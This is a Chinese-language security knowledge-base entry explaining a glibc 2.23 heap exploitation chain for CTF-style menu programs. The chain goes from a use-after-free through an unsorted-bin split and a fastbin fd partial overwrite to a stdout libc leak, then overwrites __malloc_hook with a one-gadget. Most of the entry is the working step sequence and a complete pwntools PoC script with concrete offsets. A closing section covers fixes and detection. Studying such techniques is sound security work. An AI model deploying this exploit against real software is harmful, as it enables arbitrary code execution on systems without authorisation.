---
id: binary-pwn-heap-uaf-unsorted-split-mainarena-fastbin-fd-stdout-malloc-hook
title: UAF + unsorted 切割复用块取 main_arena 指针：两级 fastbin fd 部分覆写 stdout-0x43 泄露并打 __malloc_hook
type: scenario
domain: binary
path: binary/pwn/heap
technique: uaf-unsorted-split-mainarena-fastbin-fd-stdout-leak-malloc-hook
tags:
- pwn
- heap
- uaf
- unsorted-bin
- fastbin
- stdout
- partial-overwrite
- bruteforce
- malloc-hook
- onegadget
- glibc
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1262
  verified_at: '2026-12-14T17:09:24+08:00'
  notes: 已对照原文与图15核对：UAF + 0x400 unsorted 切割残留 main_arena 指针、两级 fd 接力(0xe0→\xdd\x75→stdout-0x43)、0xfbad1800 泄露、__malloc_hook-0x23 onegadget 与原文 exp 一致；PoC 中 edit(6,0x13,...) 参数笔误已修正为 0x1b。未验证点：未在本环境复现，1/16 爆破依赖示例 libc 偏移。
url: /docs/binary/pwn/heap/binary-pwn-heap-uaf-unsorted-split-mainarena-fastbin-fd-stdout-malloc-hook/
draft: false
kb_aliases:
- unsorted 切割块残留 main_arena
- 同一块使用两次 stdout 泄露
- UAF 两级 fd 部分覆写
- 无 show stdout 泄露 malloc_hook
- stdout-0x43 1/16 爆破
---

## 一句话结论

在没有 show、但存在 UAF（free 后仍可 edit）的菜单堆题里，可以先释放一个 0x400 大块进 unsorted bin，再用若干 0x60 块切割；最后从 unsorted bin 取出的块，其数据区仍残留 `main_arena+0x58` 的 libc 指针。借助 UAF 把 fastbin 的 fd 先指向这个「残留 libc 指针的块」，再改写该指针的低 2 字节为 `_IO_2_1_stdout_-0x43` 的低位，两次 malloc 就让同一块被使用两次、返回 stdout 前 0x43 处的伪块；写 `0xfbad1800` 与清零读指针泄露 libc（约 1/16 爆破），最后 fastbin attack 把 `__malloc_hook` 改成 onegadget。

## 原理

- **UAF 提供两级 fd 改写**：程序 free 后不置空指针，edit 可写已释放块。释放 0x60 块形成 fastbin 链后，可改已释放块 fd 的低字节，把链引向另一块仍在使用的堆块。
- **unsorted 切割残留 main_arena 指针**：free 一个 0x400 块进 unsorted bin；连续 malloc 0x60 切分后，最后被取出的块是从 unsorted bin 摘除的 remainder/整块，其 `fd`/`bk` 仍指向 unsorted bin 头（`main_arena+0x58` 附近），即已分配块的用户数据前 8 字节就是 libc 指针。这把「无 show」问题转化为「让 fastbin 链复用这个块、把其中的 libc 指针当作下一个 fd」。
- **两级 fd 接力**：先 UAF 改 fastbin 头块 fd 的低字节，使链指向残留 main_arena 指针的块；该块被再次 malloc 时（同一块被用两次），其首 qword（main_arena 指针）成为 fastbin 的新 fd。再用 edit 改写这 8 字节的低 2 字节为 `_IO_2_1_stdout_-0x43` 的低 16 位；由于 main_arena 与 stdout 同在 libc 映射，高位相同，只有 bit12 所在 nibble 受 ASLR 影响，约 1/16 需爆破。
- **stdout 泄露**：下一次 malloc 返回 `_IO_2_1_stdout_-0x43` 处的伪块（其 size 字段恰好是合法 fastbin size），用户区为 `stdout-0x33`；写 `0x33` 字节填充后覆盖 `_flags=0xfbad1800`、清零三个读指针、把 `_IO_write_base` 最低字节置 0，`[write_base, write_ptr)` 窗口在下次输出时打印 libc 数据。
- **收尾**：拿到 libc 后再用 UAF 把 fastbin fd 改成 `__malloc_hook-0x23`，分配后在该处写 `b'a'*0x13 + onegadget`，下一次 malloc 触发 onegadget。
- **为什么成立**：整条链只需要 UAF 编辑 + 一次大块 unsorted 切割，不依赖 show/输出函数；stdout 泄露窗口依赖 glibc 2.23 系列中 `_IO_2_1_stdout_` 可写、无 vtable 校验。

## 触发条件

- 菜单堆题：add/free/edit 齐全，free 不置空（UAF），可编辑已释放块；程序没有 show 或无法读堆内容。
- 允许申请 0x400 级别的大块（进入 unsorted bin），也允许 0x60 级 fastbin 块；堆布局稳定。
- 目标为 glibc 2.23 系列（存在 `__malloc_hook`、`_IO_2_1_stdout_` 偏移与 exp 一致；原文未显式标注版本，偏移按目标 libc 核对）。
- 能接受约 1/16 的爆破重试（bit12 随机化，失败进程崩溃后重连）。

## 利用步骤

1. 堆风水：`malloc(0,0x400)` 后 `free(0)` 进 unsorted bin；`malloc(3..5, 0x60)` 连续切分，使最后一块（示例 chunk 5）数据区残留 `main_arena+0x58` 指针。
2. `free(3); free(4)` 形成 0x70 fastbin 链（4→3）；`edit(4, 1, '\xe0')` 用 UAF 把 fd 低字节改向残留 libc 指针的块。
3. `malloc(3, 0x60)` 取回链头；`edit(5, 2, p16(stdout-0x43 的低 16 位))` 改写残留 main_arena 指针的低 2 字节；再 `malloc(4, 0x60)` 让该块被第二次分配。
4. `malloc(5, 0x60)` 返回 `stdout-0x43` 伪块（用户区 `stdout-0x33`），`edit(5, 0x33*'\x00' + p64(0xfbad1800) + p64(0)*3 + '\x00')` 覆盖 stdout 头。
5. 读取输出：先丢弃 0x40 字节，再取 8 字节 `leak`，`libc_base = leak - 0x3c5600`（偏移按目标 libc 调整）。
6. 收尾：`free(1)` 后用 UAF `edit(1, 8, p64(__malloc_hook-0x23))`，`malloc(1,0x60); malloc(6,0x60)` 取到 hook 附近，`edit(6, 0x1b, b'a'*0x13 + p64(onegadget))`，下一次 `malloc` 触发。

## PoC

```python
from pwn import *
# 地址/偏移按目标 libc 重算；1/16 爆破失败则重连
def pwn():
    malloc(0, 0x400); malloc(1, 0x60); malloc(2, 0x20)
    free(0)
    malloc(3, 0x60); malloc(4, 0x60); malloc(5, 0x60)   # 切割 unsorted，chunk5 残留 main_arena 指针
    free(3); free(4)                                    # fastbin: 4 -> 3
    edit(4, 1, b'\xe0')                                 # UAF：fd 低字节指向残留 libc 指针的块
    malloc(3, 0x60)
    edit(5, 2, b'\xdd\x75')                             # 残留 main_arena 指针低 2 字节 -> stdout-0x43
    malloc(4, 0x60)                                     # 该块第二次被使用
    py = b'\x00'*0x33 + p64(0xfbad1800) + p64(0)*3 + b'\x00'
    malloc(5, 0x60)                                     # 返回 stdout-0x43 伪块
    edit(5, len(py), py)
    recv(0x40)
    libc_base = u64(recv(8)) - 0x3c5600
    onegadget = libc_base + 0x4526a
    fake_chunk = libc_base + libc.sym['__malloc_hook'] - 0x23
    free(1)
    edit(1, 8, p64(fake_chunk))
    malloc(1, 0x60); malloc(6, 0x60)
    edit(6, 0x1b, b'a'*0x13 + p64(onegadget))
    malloc(7, 0x60)                                     # 触发 __malloc_hook
```

说明：低字节 `0xe0`、`\xdd\x75` 与 `0x3c5600` 均取自原文示例环境，需按目标堆布局/libc 重算；脚本外层用循环重试覆盖 1/16 爆破。

## 变体与关联

- 变体：若只能申请 fastbin 大小（≤0x60），需先伪造 0xd1 的 unsorted 块与 fastbin 块重叠才能得到 main_arena 指针，见 [[binary-pwn-heap-no-show-fastbin-unsorted-overlap-stdout-bruteforce-malloc-hook]]。
- 变体：stdout 泄露窗口的通用做法（0xfbad1800 + write_base 低字节）见 [[binary-pwn-heap-stdout-partial-overwrite-libc-leak]]；泄露后可把收尾换成 `__free_hook`/setcontext 等。
- 关联：unsorted bin attack 放大 global_max_fast（[[binary-pwn-heap-unsorted-bin-global-max-fast-bss-fake-fastbin-free-hook]]）、fastbin dup 打 hook。
- 边界：glibc ≥2.34 无 `__malloc_hook`；高版本 tcache/safe-linking 会改变 fastbin 行为；stdout 伪块的 size 字段与对齐依赖具体 libc。

## 检测与防御

- 修复根因：free 后置空指针、禁止 edit 已释放块；add 的 index/size 严格校验。
- 加固：升级 glibc（移除 hooks、启用 tcache key/safe-linking 与 FILE 校验）、Full RELRO + PIE + Canary。
- 检测：fastbin fd 指向 libc 数据段（stdout 附近）、`_IO_2_1_stdout_._flags` 变为 0xfbad1800、`__malloc_hook` 被写、输出中出现大量非预期 libc 指针。
